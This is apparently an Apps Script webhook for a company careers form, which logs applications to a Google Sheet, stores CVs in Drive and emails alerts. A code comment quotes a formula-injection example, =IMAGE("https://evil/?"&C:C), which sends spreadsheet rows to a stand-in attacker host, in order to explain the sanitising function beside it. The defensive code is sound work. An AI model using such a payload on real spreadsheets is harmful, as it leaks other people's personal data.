/**
 * Arcvel careers form → Google Sheet webhook.
 *
 * This is separate from the contact-form webhook (google-sheet-webhook.gs) so
 * job applications live in their own spreadsheet, never in the leads sheet.
 *
 * Setup:
 *  1. Create a NEW Google Sheet named e.g. "Arcvel Careers" (in the Google
 *     account for business@arcvel.tech). Do not reuse the leads sheet.
 *  2. Extensions → Apps Script. Delete the sample code, paste ALL of this file.
 *  3. (Optional but recommended) set a shared secret: replace the empty string
 *     in SECRET below with any random string, and put the SAME value in
 *     .env.local as CAREERS_SHEET_WEBHOOK_TOKEN. Leave both empty to skip the check.
 *  4. Deploy → New deployment → type "Web app".
 *     (Updating an existing deployment? Deploy → Manage deployments → edit →
 *      Version: "New version". Saving the code alone does NOT change the live URL's code.)
 *       - Execute as: Me
 *       - Who has access: Anyone
 *     Click Deploy, authorize when prompted (Sheets, Drive, and sending email),
 *     and copy the Web app URL.
 *  5. Put that URL in .env.local as CAREERS_SHEET_WEBHOOK_URL, then restart
 *     `next dev`. In production, set CAREERS_SHEET_WEBHOOK_URL (and the token)
 *     as secrets on the Cloudflare Worker.
 *
 * Each application is appended as one row to an "Applications" tab (created on
 * first run, with a header row). The CV is saved to the Drive folder CV_FOLDER
 * (created on first use, private to this account), linked from the row, and
 * attached to an alert email sent to NOTIFY_TO (Gmail quota: ~100 emails/day).
 */

var SECRET = '' // must match CAREERS_SHEET_WEBHOOK_TOKEN in .env.local (empty = no check)
var NOTIFY_TO = 'business@arcvel.tech' // where application alerts are emailed (empty = no email)
var CV_FOLDER = 'Arcvel Applications — CVs' // Drive folder that stores uploaded CVs

var HEADERS = ['Timestamp', 'Role', 'Name', 'Email', 'Phone', 'Location', 'Experience', 'Notice period', 'LinkedIn', 'Portfolio / GitHub', 'Heard via', 'CV', 'Why this role']

var FIELDS = [['Role', 'role'], ['Name', 'name'], ['Email', 'email'], ['Phone', 'phone'], ['Location', 'location'], ['Experience', 'experience'], ['Notice period', 'notice'], ['LinkedIn', 'linkedin'], ['Portfolio / GitHub', 'portfolio'], ['Heard via', 'referral']]

function doPost(e) {
  var lock = LockService.getScriptLock()
  lock.waitLock(30000) // serialize concurrent submissions so rows never collide
  try {
    var data = JSON.parse(e.postData.contents)

    if (SECRET && data.token !== SECRET) {
      return json({ ok: false, error: 'unauthorized' })
    }

    // Save the CV first so the row can link to it. If Drive fails, the row is
    // still written (the record matters most) and says so.
    var cvBlob = null
    var cvUrl = ''
    try {
      if (data.cv && data.cv.data) {
        cvBlob = Utilities.newBlob(Utilities.base64Decode(data.cv.data), data.cv.type, data.cv.name)
        cvUrl = cvFolder().createFile(cvBlob).getUrl()
      }
    } catch (err) {
      console.error('CV upload to Drive failed', err)
    }

    var ss = SpreadsheetApp.getActiveSpreadsheet()
    var sheet = ss.getSheetByName('Applications') || ss.insertSheet('Applications')
    // Header is (re)written whenever it's missing or out of date, so an existing
    // sheet from an older version of this script picks up new columns.
    if (sheet.getLastRow() === 0 || sheet.getRange(1, 1, 1, HEADERS.length).getValues()[0].join('|') !== HEADERS.join('|')) {
      sheet.getRange(1, 1, 1, HEADERS.length).setValues([HEADERS]).setFontWeight('bold')
      sheet.setFrozenRows(1)
    }
    sheet.appendRow([
      new Date(),
      cell(data.role),
      cell(data.name),
      cell(data.email),
      cell(data.phone),
      cell(data.location),
      cell(data.experience),
      cell(data.notice),
      cell(data.linkedin),
      cell(data.portfolio),
      cell(data.referral),
      cvUrl || (cvBlob ? 'Upload failed — see alert email' : 'Not attached'),
      cell(data.note),
    ])

    // The row is the record; a failed alert email must not fail the submission.
    var mailed = false
    try {
      mailed = sendAlert(data, cvBlob, cvUrl)
    } catch (err) {
      console.error('Alert email failed', err)
    }
    return json({ ok: true, mailed: mailed })
  } catch (err) {
    return json({ ok: false, error: String(err) })
  } finally {
    lock.releaseLock()
  }
}

function cvFolder() {
  var folders = DriveApp.getFoldersByName(CV_FOLDER)
  return folders.hasNext() ? folders.next() : DriveApp.createFolder(CV_FOLDER)
}

function sendAlert(data, cvBlob, cvUrl) {
  if (!NOTIFY_TO) return false
  var rows = FIELDS.map(function (f) {
    return '<tr><td style="padding:6px 16px 6px 0;color:#8d9aaa;font:14px/1.5 sans-serif;vertical-align:top">' + esc(f[0]) + '</td><td style="padding:6px 0;color:#0b0f14;font:14px/1.5 sans-serif">' + esc(data[f[1]] || '—') + '</td></tr>'
  }).join('')
  var cvLine = cvUrl ? '<p style="font:14px sans-serif"><a href="' + esc(cvUrl) + '">Open CV in Drive</a> (also attached)</p>' : ''
  var html = '<div style="max-width:560px"><h2 style="font:600 18px sans-serif;color:#0b0f14">New application — ' + esc(data.role || 'Unknown role') + '</h2><table style="border-collapse:collapse;margin:12px 0">' + rows + '</table>' + cvLine + '<p style="color:#8d9aaa;font:14px sans-serif;margin:16px 0 4px">Why this role</p><p style="color:#0b0f14;font:14px/1.7 sans-serif;white-space:pre-wrap">' + esc(data.note || '') + '</p></div>'
  var text = FIELDS.map(function (f) { return f[0] + ': ' + (data[f[1]] || '—') }).join('\n') + (cvUrl ? '\nCV: ' + cvUrl : '') + '\n\nWhy this role:\n' + (data.note || '')
  // The recipient is fixed; the applicant's address only goes in replyTo, so
  // the form can never be used to send mail to anyone else.
  var mail = {
    to: NOTIFY_TO,
    replyTo: data.email || undefined,
    name: 'Arcvel Careers',
    subject: 'New application: ' + (data.role || 'Unknown role') + ' — ' + (data.name || 'Unknown'),
    htmlBody: html,
    body: text,
  }
  if (cvBlob) mail.attachments = [cvBlob]
  MailApp.sendEmail(mail)
  return true
}

// Sheets runs any value starting with = + - @ as a formula, so an applicant
// could submit e.g. =IMAGE("https://evil/?"&C:C) to leak other rows when the
// sheet is opened. A leading apostrophe forces it to be stored as plain text.
function cell(v) {
  var s = String(v || '')
  return /^[=+\-@\t\r]/.test(s) ? "'" + s : s
}

function esc(s) {
  return String(s).replace(/[&<>"']/g, function (c) {
    return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
  })
}

function json(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj)).setMimeType(ContentService.MimeType.JSON)
}
